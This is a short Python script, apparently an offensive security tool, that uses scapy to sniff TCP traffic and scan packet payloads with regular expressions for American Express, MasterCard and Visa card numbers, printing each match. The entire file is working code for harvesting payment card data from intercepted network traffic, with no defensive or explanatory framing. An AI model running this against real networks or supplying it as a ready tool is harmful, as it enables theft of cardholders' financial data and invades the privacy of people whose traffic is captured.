import re
from scapy.all import conf, sniff
from scapy.packet import Packet

def findCreditCard(pkt: Packet) -> None:
    raw = pkt.sprintf("%Raw.load%")
    americaRE = re.findall("3[47][0-9]{13}", raw)
    masterRE = re.findall("5[1-5][0-9]{14}", raw)
    visaRE = re.findall("4[0-9]{12}(?:[0-9]{3})?", raw)
    if americaRE:
        print(f"[+] Found American Express card: {americaRE[0]}")
    if masterRE:
        print(f"[+] Found MasterCard card: {masterRE[0]}")
    if visaRE:
        print(f"[+] Found Visa Card: {visaRE[0]}")

def main() -> None:
    conf.iface = ""
    try:
        print("[*] Starting Credit Card Sniffer...")
        sniff(filter="tcp", prn=findCreditCard, store=0)
    except KeyboardInterrupt:
        exit(0)

if __name__ == "__main__":
    main()
